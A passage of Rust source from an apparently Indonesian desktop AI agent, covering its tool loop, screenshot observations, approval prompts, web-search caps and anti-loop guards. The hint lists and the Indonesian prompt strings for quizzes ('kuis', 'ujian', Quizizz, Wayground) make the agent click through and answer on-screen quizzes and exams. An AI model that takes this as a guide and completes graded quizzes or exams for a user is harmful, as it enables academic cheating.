            "scroll", "close", "play", "pause", "skip", "watch", "read", "look", "see",
            "show", "user", "card", "button", "link", "app", "browser", "screen", "page",
            "site", "left", "right", "top", "bottom", "center", "middle", "purple",
            "blue", "green", "red", "black", "white", "this", "that", "here", "there",
        ];
        return LIVE_DEICTICS.iter().any(|h| low.contains(h));
    }
    false
}

pub(crate) fn prompt_targets_current_screen(text: &str) -> bool {
    let low = text.trim().to_ascii_lowercase();
    if low.is_empty() {
        return false;
    }
    const HINTS: &[&str] = &[
        "layar",
        "screen",
        "kuis",
        "quiz",
        "soal",
        "klik",
        "click",
        "tombol",
        "button",
        "scroll",
        "gulir",
        "form",
        "halaman",
        "page",
        "browser",
        "kerjain",
        "kerjakan",
        "jawab",
        "isi ",
        "pilih",
        "select",
        "pick ",
        "choose",
        "switch",
        "profil",
        "profile",
        "akun",
        "account",
        "sign in",
        "log in",
        "login",
        "pencet",
        "tekan",
        "press ",
        "tap ",
        "geser",
        "kartu",
        "card",
        "opsi",
        "option",
        "pilihan",
        "chrome",
        "tunjukkan",
        "tunjukin",
        "highlight",
        "lingkari",
        "circle",
        "tandai",
        "coret",
        "annotate",
        "lanjutin",
        "lanjutkan",
        "next",
        "centang",
        "ketik di",
        "type ",
        "di atas",
        "paling atas",
        "top ",
        "pertama",
        "first",
        "kedua",
        "second",
        "ketiga",
        "third",
        "video",
        "hasil",
        "putar",
        "play",
        "tutup",
        "close",
        "buka yang",
        "baris",
        "bagian",
        "gambar",
        "foto",
        "yang ini",
        "lihat ini",
        "on screen",
        "what's on",
        "what is on",
    ];
    HINTS.iter().any(|h| low.contains(h))
}

pub(crate) fn format_dive_cursor_summary(raw: &str, ok: bool) -> String {
    let first_line = raw
        .lines()
        .map(str::trim)
        .find(|l| !l.is_empty())
        .unwrap_or("")
        .trim_start_matches(['•', '-', '*', ' ']);
    if first_line.is_empty() {
        return if ok {
            "Selesai".to_string()
        } else {
            "Gagal".to_string()
        };
    }
    const MAX_CHARS: usize = 110;
    if first_line.chars().count() <= MAX_CHARS {
        return first_line.to_string();
    }
    let prefix: String = first_line.chars().take(MAX_CHARS).collect();
    if let Some(sp) = prefix.rfind(' ') {
        if sp >= MAX_CHARS / 2 {
            return format!("{}…", prefix[..sp].trim_end());
        }
    }
    format!("{}…", prefix.trim_end())
}

fn quantized_tool_sig(name: &str, args: &Map<String, Value>) -> String {
    if name != "desktop_action" {
        return format!("{}:{}", name, Value::Object(args.clone()));
    }
    let act = args
        .get("action")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    let tgt = args
        .get("target")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    let eid = args.get("elem_id").and_then(|v| v.as_u64()).unwrap_or(0);
    let nx = args
        .get("norm_x")
        .and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64)))
        .map(|v| v / 20);
    let ny = args
        .get("norm_y")
        .and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64)))
        .map(|v| v / 20);
    let px = args.get("x").and_then(|v| v.as_i64()).map(|v| v / 30);
    let py = args.get("y").and_then(|v| v.as_i64()).map(|v| v / 30);
    let dir = args.get("dir").and_then(|v| v.as_str()).unwrap_or("");
    let text = args.get("text").and_then(|v| v.as_str()).unwrap_or("");
    format!(
        "desktop_action:a={act}|t={tgt}|e={eid}|n={nx:?},{ny:?}|p={px:?},{py:?}|d={dir}|txt={}",
        text.chars().take(24).collect::<String>()
    )
}

fn is_desktop_visual_tool(name: &str) -> bool {
    matches!(
        name,
        "open_app"
            | "focus_window"
            | "list_windows"
            | "open_tab"
            | "screen_inspect"
            | "inspect_ui_table"
            | "desktop_action"
            | "background_act"
            | "dexter_point"
            | "draw_guide"
            | "browser_snapshot"
            | "browser_act"
            | "desktop_snapshot"
            | "desktop_act"
    )
}

struct PointerCleanupGuard {
    overlay: Arc<crate::ui::guide_overlay::GuideOverlayController>,
    active: Arc<AtomicBool>,
}

impl Drop for PointerCleanupGuard {
    fn drop(&mut self) {
        if self.active.load(Ordering::Relaxed) {
            self.overlay.hide_pointer_unless_done();
        }
    }
}

#[allow(clippy::too_many_arguments)]
async fn run_agent_loop(
    svc: &BackendServices,
    text: &str,
    attachments: &[PastedAttachment],
    silent: bool,
    surface: RouterSurface,
    ask_run_id: Option<u64>,
    session_id: Option<String>,
    cancel: Option<Arc<AtomicBool>>,
) -> ExecutionOutput {
    let active_sid = session_id
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| crate::logic::router::active_session_id(&svc.store));
    let prior_cp = get_session_interrupted(&svc.store, Some(&active_sid));
    let continuing = prior_cp.is_some() && is_continue_prompt(text);
    // Clear stale interrupted checkpoint as soon as the user issues a fresh command so
    // old unfinished tasks NEVER hijack new turns or repeat previous actions.
    if prior_cp.is_some() && !continuing {
        set_session_interrupted(&svc.store, Some(&svc.ui), Some(&active_sid), None);
    }

    let settings_now = svc.store.get_settings();
    let dive_mode = settings_now.dive_mode && surface != RouterSurface::Conversation;
    let mut sys_prompt = if dive_mode {
        build_dive_system_prompt(&svc.store)
    } else {
        build_agent_system_prompt(&svc.store, surface)
    };
    if continuing {
        if let Some(ref cp) = prior_cp {
            sys_prompt.push_str("\n\n");
            sys_prompt.push_str(&format_interrupted_context(cp));
        }
    }

    let mut messages: Vec<Value> = vec![json!({ "role": "system", "content": sys_prompt })];
    let sum = format_attachment_summary(attachments);
    let dedup_str = if sum.is_empty() {
        text.trim().to_string()
    } else {
        format!("{} {}", sum, text.trim()).trim().to_string()
    };
    let hist_limit = if dive_mode {
        2
    } else if surface == RouterSurface::Voice {
        4
    } else {
        8
    };
    let mut added_history = false;
    for entry in convo_recent_for_session(&svc.store, Some(&active_sid), hist_limit) {
        if entry.role == "user" && (entry.text.trim() == text.trim() || entry.text.trim() == dedup_str) {
            continue;
        }
        let msg = json!({ "role": entry.role, "content": entry.text });
        if entry.role == "user" {
            push_or_merge_user_message(&mut messages, msg);
        } else {
            messages.push(msg);
        }
        added_history = true;
    }
    let prompt_for_turn = if added_history && !continuing && surface != RouterSurface::Conversation {
        format!(
            "[PERINTAH BARU GILIRAN INI — JALANKAN HANYA INI, JANGAN ULANGI AKSI/PENCARIAN GILIRAN LAMA]: {}",
            text.trim()
        )
    } else {
        text.to_string()
    };
    let (mut user_msg, plain_fallback, used_images) =
        build_user_message_with_attachments(svc, &prompt_for_turn, attachments).await;

    // Vision-First Turn 0: merge live screenshot into `user_msg` (NEVER push two consecutive user
    // messages!) when in Dive mode, screen-targeting prompts, or Live Voice (Hybrid or Local Live).
    let mut vision_obs_enabled = true;
    let mut turn0_screen_attached = false;
    let is_live_voice = surface == RouterSurface::Voice
        && (svc.voice.hotkeys.is_live() || svc.realtime_live.is_active());
    let live_voice_stream = is_live_voice
        && (settings_now.ai_screen_stream_enabled || svc.realtime_live.is_active());
    if !used_images && should_attach_turn0_screenshot(text, dive_mode, live_voice_stream) {
        if let Some((data_url, sw, sh)) = capture_screen_data_url(svc) {
            merge_screen_into_user_msg(
                &mut user_msg,
                "Screenshot layar aktif saat ini (baca langsung sebelum/saat aksi; jika target seperti profil Chrome/tombol/kartu terlihat, langsung klik pakai desktop_action tanpa PowerShell!).",
                &data_url,
                sw,
                sh,
            );
            turn0_screen_attached = true;
        }
    }
    push_or_merge_user_message(&mut messages, user_msg);

    let seed_prompt = if continuing {
        prior_cp
            .as_ref()
            .map(|c| c.original_prompt.clone())
            .filter(|s| !s.trim().is_empty())
            .unwrap_or_else(|| dedup_str.clone())
    } else {
        dedup_str.clone()
    };
    let mut seed_steps = if continuing {
        prior_cp
            .as_ref()
            .map(|c| c.steps.clone())
            .unwrap_or_default()
    } else {
        Vec::new()
    };
    if seed_steps.len() > 8 {
        let excess = seed_steps.len() - 8;
        seed_steps.drain(..excess);
    }

    let mut guard = RunCheckpointGuard {
        store: svc.store.clone(),
        ui: svc.ui.clone(),
        session_id: active_sid.clone(),
        surface_label: surface_label(surface).to_string(),
        original_prompt: seed_prompt,
        cancel: cancel.clone(),
        steps: seed_steps,
        failure_reason: None,
        partial_note: String::new(),
        finished_ok: false,
    };

    let mut executed_cmds: Vec<String> = Vec::new();
    let mut last_ok: Option<bool> = None;
    let mut voice_steps: Vec<VoiceStepStatus> = Vec::new();
    let mut last_err_sig = String::new();
    let mut consecutive_err_count = 0u32;
    let mut recent_tool_sigs: std::collections::VecDeque<String> = std::collections::VecDeque::new();
    let mut no_change_streak = 0u32;
    let mut no_change_click_streak = 0u32;
    let prompt_low_for_loop = text.to_ascii_lowercase();
    let is_quiz_prompt = ["kuis", "quiz", "soal", "wayground", "quizizz", "attempt", "ujian"]
        .iter()
        .any(|k| prompt_low_for_loop.contains(k));
    let mut web_search_calls = 0usize;
    let mut web_fetch_calls = 0usize;
    let pointer_active = Arc::new(AtomicBool::new(false));
    let _pointer_guard = PointerCleanupGuard {
        overlay: Arc::clone(&svc.guide_overlay),
        active: Arc::clone(&pointer_active),
    };
    if dive_mode {
        pointer_active.store(true, Ordering::Relaxed);
        svc.guide_overlay.ensure_window_started(svc.ui.clone());
        svc.voice.hotkeys.set_escape_captured(true);
        svc.guide_overlay
            .set_pointer_thinking_here(format!("Dive: {}", format_dive_cursor_summary(text, true)));
    }

    for turn in 0..MAX_STEPS {
        if is_cancelled(&cancel) {
            return cancelled_output();
        }
        compact_old_image_observations(&mut messages, 1);
        if turn >= 3 {
            compact_old_snapshot_observations(&mut messages, 4);
        }
        if pointer_active.load(Ordering::Relaxed) && turn > 0 {
            svc.guide_overlay.set_pointer_thinking_here(if dive_mode {
                "Dive..."
            } else {
                "AI sedang berpikir..."
            });
        }
        let mut turn_res = agent_step(&svc.store, Some(&svc.ui), surface, &messages, true).await;
        if is_cancelled(&cancel) {
            return cancelled_output();
        }
        if let Some(err) = turn_res.error.as_deref() {
            let has_imgs = messages_contain_image(&messages);
            let disposition = classify_vision_turn_error(err, has_imgs);
            if disposition != VisionErrorDisposition::NotImageRelated
                && (used_images || turn0_screen_attached || vision_obs_enabled)
            {
                let mut stripped_msgs = messages.clone();
                strip_all_message_images(&mut stripped_msgs);
                if turn == 0 && used_images {
                    if let Some(last_u) = stripped_msgs
                        .iter_mut()
                        .rev()
                        .find(|m| m.get("role").and_then(|r| r.as_str()) == Some("user"))
                    {
                        *last_u = json!({ "role": "user", "content": plain_fallback });
                    }
                }
                let retry_res =
                    agent_step(&svc.store, Some(&svc.ui), surface, &stripped_msgs, true).await;
                if is_cancelled(&cancel) {
                    return cancelled_output();
                }
                match disposition {
                    VisionErrorDisposition::ExplicitImageRejection => {
                        vision_obs_enabled = false;
                        messages = stripped_msgs;
                        turn_res = retry_res;
                    }
                    VisionErrorDisposition::ProbeRetryWithoutImages => {
                        // Only permanently disable vision if stripping images actually resolved the 400/422.
                        if retry_res.error.is_none() {
                            vision_obs_enabled = false;
                            messages = stripped_msgs;
                            turn_res = retry_res;
                        }
                    }
                    VisionErrorDisposition::NotImageRelated => {}
                }
            }
        }
        if let Some(err) = turn_res.error {
            if is_cancelled(&cancel) {
                return cancelled_output();
            }
            guard.failure_reason = Some(err.clone());
            guard.partial_note = executed_cmds.join(" -> ");
            let short_err = format_dive_cursor_summary(&err, false);
            if dive_mode {
                pointer_active.store(false, Ordering::Relaxed);
                svc.guide_overlay.set_pointer_done_here(&short_err, false);
            }
            if !(surface == RouterSurface::Voice && is_router_unavailable_err(&err)) {
                let spoken_or_shown = if dive_mode {
                    short_err.as_str()
                } else {
                    err.as_str()
                };
                if !dive_mode {
                    say_if_enabled_cancellable(svc, silent, &cancel, spoken_or_shown);
                }
                if surface == RouterSurface::Voice && !dive_mode {
                    set_voice_ui_if_active(
                        svc,
                        &cancel,
                        "Gagal",
                        spoken_or_shown,
                        if voice_steps.is_empty() {
                            None
                        } else {
                            Some(voice_steps)
                        },
                    );
                }
            }
            return ExecutionOutput {
                text: err,
                cmd: executed_cmds.join(" && "),
                cmd_ok: last_ok,
                ok: false,
            };
        }

        if turn_res.tool_calls.is_empty() {
            if is_cancelled(&cancel) {
                return cancelled_output();
            }
            guard.finished_ok = true;
            let final_text = clean_markdown(&turn_res.content);
            let short_pill = format_dive_cursor_summary(&final_text, true);
            if dive_mode {
                pointer_active.store(false, Ordering::Relaxed);
                svc.guide_overlay.set_pointer_done_here(&short_pill, true);
            }
            let voice_display = if dive_mode {
                short_pill.as_str()
            } else {
                final_text.as_str()
            };
            if !dive_mode {
                say_if_enabled_cancellable(svc, silent, &cancel, voice_display);
            }
            if surface == RouterSurface::Voice && !dive_mode {
                set_voice_ui_if_active(
                    svc,
                    &cancel,
                    "Selesai",
                    voice_display,
                    if voice_steps.is_empty() {
                        None
                    } else {
                        Some(voice_steps)
                    },
                );
            }
            return ExecutionOutput {
                text: if dive_mode { short_pill } else { final_text },
                cmd: executed_cmds.join(" && "),
                cmd_ok: if executed_cmds.is_empty() {
                    None
                } else {
                    last_ok.or(Some(true))
                },
                ok: true,
            };
        }

        if let Some(raw_msg) = turn_res.raw_assistant_msg {
            messages.push(raw_msg);
        }

        let mut text_observations: Vec<String> = Vec::new();
        let mut ran_visual_tool = false;
        let mut loop_detected_this_turn = false;

        for tc in &turn_res.tool_calls {
            if is_cancelled(&cancel) {
                return cancelled_output();
            }
            if let Some(block_msg) = should_block_tool_for_image_qa(used_images, text, &tc.name) {
                if turn_res.used_native_tools {
                    messages.push(json!({
                        "role": "tool",
                        "tool_call_id": tc.id,
                        "content": block_msg,
                    }));
                } else {
                    text_observations.push(format!("[HASIL {}]: {}", tc.name, block_msg));
                }
                continue;
            }
            if tc.name == "shell" {
                let shell_cmd = tc
                    .args
                    .get("cmd")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .trim();
                if let Some(block_msg) =
                    should_block_shell_in_live_voice(is_live_voice, text, shell_cmd)
                {
                    crate::backend::logfile::append(&format!(
                        "[live][shell_blocked] live={} cmd=\"{}\"",
                        is_live_voice,
                        shell_cmd.chars().take(120).collect::<String>()
                    ));
                    // Trigger a fresh live screenshot observation so the model immediately clicks visually!
                    ran_visual_tool = true;
                    if turn_res.used_native_tools {
                        messages.push(json!({
                            "role": "tool",
                            "tool_call_id": tc.id,
                            "content": block_msg,
                        }));
                    } else {
                        text_observations.push(format!("[HASIL shell]: {}", block_msg));
                    }
                    continue;
                }
            }
            if tc.name == "web_search" {
                if web_search_calls >= MAX_WEB_SEARCHES_PER_TURN {
                    let cap_msg = "Batas pencarian web per pertanyaan (2x) tercapai. Gunakan hasil yang sudah ada dan pengetahuan dasarmu untuk langsung menjawab pengguna dengan singkat.";
                    if turn_res.used_native_tools {
                        messages.push(json!({
                            "role": "tool",
                            "tool_call_id": tc.id,
                            "content": cap_msg,
                        }));
                    } else {
                        text_observations.push(format!("[HASIL web_search]: {}", cap_msg));
                    }
                    continue;
                }
                web_search_calls += 1;
            } else if tc.name == "web_fetch" {
                if web_fetch_calls >= MAX_WEB_FETCHES_PER_TURN {
                    let cap_msg = "Batas pembacaan halaman web per pertanyaan (2x) tercapai. Segera rangkum dan jawab langsung dari data yang sudah ada.";
                    if turn_res.used_native_tools {
                        messages.push(json!({
                            "role": "tool",
                            "tool_call_id": tc.id,
                            "content": cap_msg,
                        }));
                    } else {
                        text_observations.push(format!("[HASIL web_fetch]: {}", cap_msg));
                    }
                    continue;
                }
                web_fetch_calls += 1;
            }
            let step = PlanStep {
                tool: tc.name.clone(),
                args: tc.args.clone(),
            };
            let label = friendly_step_label(&step);
            let v_idx = voice_steps.len();
            voice_steps.push(VoiceStepStatus {
                label: label.clone(),
                state: StepProgress::Pending,
            });

            let access_mode = svc.store.get_settings().dn_ai_access_mode;
            if let Some((title, detail)) = step_needs_approval(&step, &access_mode) {
                if surface == RouterSurface::Voice {
                    set_voice_ui_if_active(
                        svc,
                        &cancel,
                        "Menunggu Izin...",
                        &title,
                        if dive_mode { None } else { Some(voice_steps.clone()) },
                    );
                } else if surface == RouterSurface::Conversation {
                    svc.ui.send(UiEvent::ConvoHarnessStep {
                        cmd: label.clone(),
                        running: true,
                        ok: None,
                    });
                }
                if let Some(rid) = ask_run_id {
                    svc.ui.send(UiEvent::AskHarnessStep {
                        run_id: rid,
                        step_label: tc.name.clone(),
                        cmd_display: Some(label.clone()),
                        done: false,
                        ok: true,
                    });
                }

                // In Dive mode the Ask popup auto-dismisses on submit, so inline Ask approval would be
                // invisible and deadlock — always route Dive approvals to the visible standalone approval card.
                let approved = if !dive_mode {
                    if let Some(rid) = ask_run_id {
                        request_ask_inline_approval(svc, rid, &tc.name, &title, &detail).await
                    } else {
                        request_user_approval(svc, &tc.name, &title, &detail).await
                    }
                } else {
                    request_user_approval(svc, &tc.name, &title, &detail).await
                };
                if is_cancelled(&cancel) {
                    return cancelled_output();
                }

                if !approved {
                    voice_steps[v_idx].state = StepProgress::Failed;
                    executed_cmds.push(label.clone());
                    last_ok = Some(false);
                    guard.steps.push(InterruptedStep {
                        tool: tc.name.clone(),
                        args: compact_step_summary(&Value::Object(tc.args.clone()).to_string(), 140),
                        summary: "Dibatalkan/ditolak pengguna".to_string(),
                        ok: false,
                    });
                    if guard.steps.len() > 8 {
                        let excess = guard.steps.len() - 8;
                        guard.steps.drain(..excess);
                    }
                    if let Some(rid) = ask_run_id {
                        svc.ui.send(UiEvent::AskHarnessStep {
                            run_id: rid,
                            step_label: tc.name.clone(),
                            cmd_display: Some(label.clone()),
                            done: true,
                            ok: false,
                        });
                    } else if surface == RouterSurface::Conversation {
                        svc.ui.send(UiEvent::ConvoHarnessStep {
                            cmd: label.clone(),
                            running: false,
                            ok: Some(false),
                        });
                    }
                    let cancel_obs = "Aksi dibatalkan/ditolak oleh pengguna.".to_string();
                    if turn_res.used_native_tools {
                        messages.push(json!({
                            "role": "tool",
                            "tool_call_id": tc.id,
                            "content": cancel_obs,
                        }));
                    } else {
                        text_observations.push(format!("[HASIL {}]: {}", tc.name, cancel_obs));
                    }
                    continue;
                }
            }

            if is_cancelled(&cancel) {
                return cancelled_output();
            }
            if is_desktop_visual_tool(&tc.name) {
                ran_visual_tool = true;
                pointer_active.store(true, Ordering::Relaxed);
                svc.guide_overlay.ensure_window_started(svc.ui.clone());
                svc.voice.hotkeys.set_escape_captured(true);
                if dive_mode
                    || matches!(
                        tc.name.as_str(),
                        "open_app"
                            | "focus_window"
                            | "list_windows"
                            | "open_tab"
                            | "screen_inspect"
                            | "inspect_ui_table"
                            | "browser_snapshot"
                            | "desktop_snapshot"
                    )
                {
                    svc.guide_overlay
                        .set_pointer_thinking_here(label.chars().take(36).collect::<String>());
                }
            }
            let call_sig = quantized_tool_sig(&tc.name, &tc.args);
            let repeat_hits = recent_tool_sigs.iter().filter(|s| **s == call_sig).count();
            let alternating_cycle = recent_tool_sigs.len() >= 3
                && recent_tool_sigs.get(recent_tool_sigs.len() - 2) == Some(&call_sig)
                && recent_tool_sigs.get(recent_tool_sigs.len() - 3)
                    == recent_tool_sigs.back();
            if (repeat_hits >= 1 || alternating_cycle) && is_desktop_visual_tool(&tc.name) {
                loop_detected_this_turn = true;
            }
            recent_tool_sigs.push_back(call_sig);
            while recent_tool_sigs.len() > 10 {
                recent_tool_sigs.pop_front();
            }
            voice_steps[v_idx].state = StepProgress::Active;
            if let Some(rid) = ask_run_id {
                svc.ui.send(UiEvent::AskHarnessStep {
                    run_id: rid,
                    step_label: tc.name.clone(),
                    cmd_display: Some(label.clone()),
                    done: false,
                    ok: true,
                });
            } else if surface == RouterSurface::Conversation {
                svc.ui.send(UiEvent::ConvoHarnessStep {
                    cmd: label.clone(),
                    running: true,
                    ok: None,
                });
            } else if surface == RouterSurface::Voice && !dive_mode {
                set_voice_ui_if_active(svc, &cancel, "Menjalankan...", &label, Some(voice_steps.clone()));
            }

            let args_preview =
                compact_step_summary(&Value::Object(tc.args.clone()).to_string(), 140);
            let step_idx = guard.steps.len();
            guard.steps.push(InterruptedStep {
                tool: tc.name.clone(),
                args: args_preview,
                summary: "Terhenti saat langkah ini sedang berjalan".to_string(),
                ok: false,
            });
            let exec_res = execute_tool_ext(svc, &tc.name, &tc.args, false, cancel.clone()).await;
            let ok = exec_res.is_ok();
            let step_sum = match &exec_res {
                Ok(s) => compact_step_summary(s, 280),
                Err(e) => compact_step_summary(e, 280),
            };
            if let Some(st) = guard.steps.get_mut(step_idx) {
                st.summary = step_sum;
                st.ok = ok;
            }
            if guard.steps.len() > 8 {
                let excess = guard.steps.len() - 8;
                guard.steps.drain(..excess);
            }
            if is_cancelled(&cancel) {
                return cancelled_output();
            }
            voice_steps[v_idx].state = if ok {
                StepProgress::Done
            } else {
                StepProgress::Failed
            };
            executed_cmds.push(label.clone());
            last_ok = Some(ok);

            if let Some(rid) = ask_run_id {
                svc.ui.send(UiEvent::AskHarnessStep {
                    run_id: rid,
                    step_label: tc.name.clone(),
                    cmd_display: Some(label.clone()),
                    done: true,
                    ok,
                });
            } else if surface == RouterSurface::Conversation {
                svc.ui.send(UiEvent::ConvoHarnessStep {
                    cmd: label.clone(),
                    running: false,
                    ok: Some(ok),
                });
            } else if surface == RouterSurface::Voice && !dive_mode {
                set_voice_ui_if_active(svc, &cancel, "Menjawab", "", Some(voice_steps.clone()));
            }

            let is_click_like = tc.name == "desktop_action"
                && matches!(
                    tc.args.get("action").and_then(|v| v.as_str()).unwrap_or(""),
                    "click" | "press" | "double_click" | "click_xy"
                );
            let mut obs_raw = match exec_res {
                Ok(s) => {
                    last_err_sig.clear();
                    consecutive_err_count = 0;
                    if s.contains("[layar belum berubah") {
                        no_change_streak = no_change_streak.saturating_add(1);
                        if is_click_like {
                            no_change_click_streak = no_change_click_streak.saturating_add(1);
                        }
                    } else if is_desktop_visual_tool(&tc.name) {
                        no_change_streak = 0;
                        if is_click_like {
                            no_change_click_streak = 0;
                        }
                    }
                    s
                }
                Err(e) => {
                    let sig = format!("{}:{:?}", tc.name, tc.args);
                    if sig == last_err_sig {
                        consecutive_err_count = consecutive_err_count.saturating_add(1);
                    } else {
                        last_err_sig = sig;
                        consecutive_err_count = 1;
                    }
                    if consecutive_err_count >= 2 {
                        loop_detected_this_turn = true;
                        format!(
                            "ERROR: {} (gagal {}x berulang; JANGAN ulangi argumen sama — baca screenshot terbaru lalu pakai desktop_action dengan norm_x/norm_y atau scroll!)",
                            e, consecutive_err_count
                        )
                    } else {
                        format!("ERROR: {}", e)
                    }
                }
            };
            if no_change_streak >= 2 {
                loop_detected_this_turn = true;
            }
            if obs_raw.chars().count() > 6000 {
                obs_raw = obs_raw.chars().take(6000).collect();
            }
            let obs_clipped = obs_raw;

            if turn_res.used_native_tools {
                messages.push(json!({
                    "role": "tool",
                    "tool_call_id": tc.id,
                    "content": obs_clipped,
                }));
            } else {
                text_observations.push(format!("[HASIL {}]:\n{}", tc.name, obs_clipped));
            }
        }

        if !turn_res.used_native_tools && !text_observations.is_empty() {
            push_or_merge_user_message(
                &mut messages,
                json!({
                    "role": "user",
                    "content": format!(
                        "Hasil eksekusi nyata:\n{}\n\nLanjutkan langkah tool berikutnya jika perlu, atau berikan jawaban final ke pengguna.",
                        text_observations.join("\n\n")
                    )
                }),
            );
        }

        // Hard circuit breaker: if 6+ consecutive clicks produced zero screen change
        // (e.g., clicking read-only Wayground quiz review cards or an unavailable submenu),
        // stop immediately and synthesize a clean report instead of looping for minutes!
        if no_change_click_streak >= 6 {
            crate::backend::logfile::append(
                "[agent][anti_loop] breaking loop after 6 consecutive no-change clicks",
            );
            break;
        }

        // Vision-First loop: after any screen/browser/desktop action, attach ONE fresh live screenshot
        // so the model actually SEES the updated UI (quiz navigation, Next page, radio selections, etc.)!
        // Always merge into the trailing `user` message if one already exists (non-native tool path).
        if ran_visual_tool && vision_obs_enabled && !is_cancelled(&cancel) {
            tokio::time::sleep(Duration::from_millis(150)).await;
            let caption = if no_change_click_streak >= 4 {
                "[ANTI-LOOP KRITIS] Sudah 4+ klik berturut-turut tetapi layar TIDAK berubah sama sekali! Periksa screenshot ini dengan teliti: (1) Jika kuis SUDAH disubmit / menampilkan halaman Hasil/Skor/Review (read-only), ATAU tugas sudah selesai, BERHENTI memanggil tool sekarang juga dan berikan jawaban final! (2) Jika menu dropdown/effort tidak berubah saat diklik, coba desktop_action(action=\"hover\", ...) pada item/panah submenu atau screen_inspect — jika opsi memang tidak tersedia, BERHENTI dan jelaskan ke pengguna."
            } else if loop_detected_this_turn {
                if is_quiz_prompt {
                    "[ANTI-LOOP] Aksi sebelumnya berulang atau layar belum berubah! PERIKSA DULU screenshot ini: jika kuis SUDAH disubmit atau menampilkan halaman Hasil/Skor/Review (tanda benar/salah, Play Again/Finish review), itu READ-ONLY — BERHENTI segera dan laporkan hasilnya! Jika kuis masih berlangsung, DILARANG klik soal/opsi yang sama lagi; scroll bawah (dir=\"down\", amount=7) lalu klik 'Next page' atau nomor soal kosong di Quiz Navigation."
                } else {
                    "[ANTI-LOOP] Aksi sebelumnya berulang atau layar belum berubah! DILARANG mengulang klik target yang sama. Periksa screenshot terbaru ini: (1) Jika tugas sebenarnya sudah selesai, langsung beri jawaban final. (2) Jika sedang membuka submenu/effort model (mis. Low/Medium/High), coba desktop_action(action=\"hover\", norm_x=..., norm_y=...) pada baris item atau panah `>`, atau panggil screen_inspect untuk melihat elemen popup. (3) Jika mengetik di kotak chat/pencarian, gunakan screen_inspect lalu desktop_action(action=\"type\", elem_id=..., submit=true)."
                }
            } else if is_quiz_prompt {
                "Screenshot layar terbaru setelah aksi. Periksa: jika kuis SUDAH disubmit atau menampilkan halaman Hasil/Skor/Review (read-only), BERHENTI segera dan laporkan hasilnya; jika masih ada soal belum terjawab, langsung lanjutkan aksi berikutnya."
            } else {
                "Screenshot layar terbaru setelah aksi. Periksa apakah tujuan pengguna sudah tercapai; jika sudah selesai, langsung berikan jawaban final — jika belum, lanjutkan langkah berikutnya."
            };
            if let Some(screen_msg) = capture_screen_observation_msg(svc, caption) {
                push_or_merge_user_message(&mut messages, screen_msg);
            } else if loop_detected_this_turn {
                push_or_merge_user_message(
                    &mut messages,
                    json!({
                        "role": "user",
                        "content": caption
                    }),
                );
            }
        } else if loop_detected_this_turn {
            push_or_merge_user_message(
                &mut messages,
                json!({
                    "role": "user",
                    "content": "[ANTI-LOOP] Hindari mengulangi langkah yang sama; jika tugas sudah selesai (atau halaman read-only), berhenti dan jawab pengguna — jika belum, gunakan pendekatan lain (hover submenu / screen_inspect / norm_x,norm_y)."
                }),
            );
        }
    }

    if is_cancelled(&cancel) {
        return cancelled_output();
    }
    compact_old_image_observations(&mut messages, 1);
    push_or_merge_user_message(
        &mut messages,
        json!({
            "role": "user",
            "content": if dive_mode {
                "Langkah eksekusi selesai. Balas HANYA 2-8 kata ringkas untuk pil kursor (tanpa markdown)."
            } else {
                "Langkah eksekusi selesai. Ringkas semua hasil nyata yang sudah kamu temukan di atas dalam bahasa Indonesia yang jelas untuk pengguna (tanpa memanggil tool lagi)."
            }
        }),
    );
    let synth = agent_step(&svc.store, Some(&svc.ui), surface, &messages, false).await;
    if is_cancelled(&cancel) {
        return cancelled_output();
    }
    let mut synth_failed = false;
    let out = if !synth.content.trim().is_empty() {
        clean_markdown(&synth.content)
    } else if let Some(err) = synth.error {
        synth_failed = true;
        guard.failure_reason = Some(err.clone());
        guard.partial_note = executed_cmds.join(" -> ");
        err
    } else {
        "Selesai menjalankan perintah.".to_string()
    };
    if !synth_failed {
        guard.finished_ok = true;
    }
    let short_pill = format_dive_cursor_summary(&out, !synth_failed);
    if dive_mode {
        pointer_active.store(false, Ordering::Relaxed);
        svc.guide_overlay
            .set_pointer_done_here(&short_pill, !synth_failed);
    }
    let voice_display = if dive_mode {
        short_pill.as_str()
    } else {
        out.as_str()
    };
    if !dive_mode {
        say_if_enabled_cancellable(svc, silent, &cancel, voice_display);
    }
    if surface == RouterSurface::Voice && !dive_mode {
        set_voice_ui_if_active(
            svc,
            &cancel,
            if synth_failed { "Gagal" } else { "Selesai" },
            voice_display,
            if voice_steps.is_empty() {
                None
            } else {
                Some(voice_steps)
            },
        );
    }
    ExecutionOutput {
        text: if dive_mode { short_pill } else { out },
        cmd: executed_cmds.join(" && "),
        cmd_ok: last_ok.or(Some(!synth_failed)),
        ok: if synth_failed {
            false
        } else {
            last_ok.unwrap_or(true)
        },
    }
}

#[allow(clippy::too_many_arguments)]
async fn handle_ai_text_internal(
    svc: &BackendServices,
    text: &str,
    attachments: &[PastedAttachment],
    silent: bool,
    surface: RouterSurface,
    ask_run_id: Option<u64>,
    session_id: Option<String>,
    cancel: Option<Arc<AtomicBool>>,
) -> ExecutionOutput {
    if is_cancelled(&cancel) {
        return cancelled_output();
    }
    let dive_mode = svc.store.get_settings().dive_mode && surface != RouterSurface::Conversation;
    let sid = session_id.unwrap_or_else(|| crate::logic::router::active_session_id(&svc.store));
    if surface == RouterSurface::Voice {
        let initial_txt = if dive_mode {
            format_dive_cursor_summary(text, true)
        } else {
            text.to_string()
        };
        set_voice_ui_if_active(svc, &cancel, "Menjawab", &initial_txt, None);
    }

    let mut res = run_agent_loop(
        svc,
        text,
        attachments,
        silent,
        surface,
        ask_run_id,
        Some(sid.clone()),
        cancel.clone(),
    )
    .await;
    if is_cancelled(&cancel) {
        return cancelled_output();
    }
    if surface == RouterSurface::Voice && !res.ok && is_router_unavailable_err(&res.text) {
        if let Some(mut local_out) = try_local_voice_instant(svc, text, silent, &cancel).await {
            if dive_mode {
                let short_local = format_dive_cursor_summary(&local_out.text, local_out.ok);
                svc.guide_overlay
                    .set_pointer_done_here(&short_local, local_out.ok);
                local_out.text = short_local;
            }
            res = local_out;
        } else {
            let err_display = if dive_mode {
                format_dive_cursor_summary(&res.text, false)
            } else {
                res.text.clone()
            };
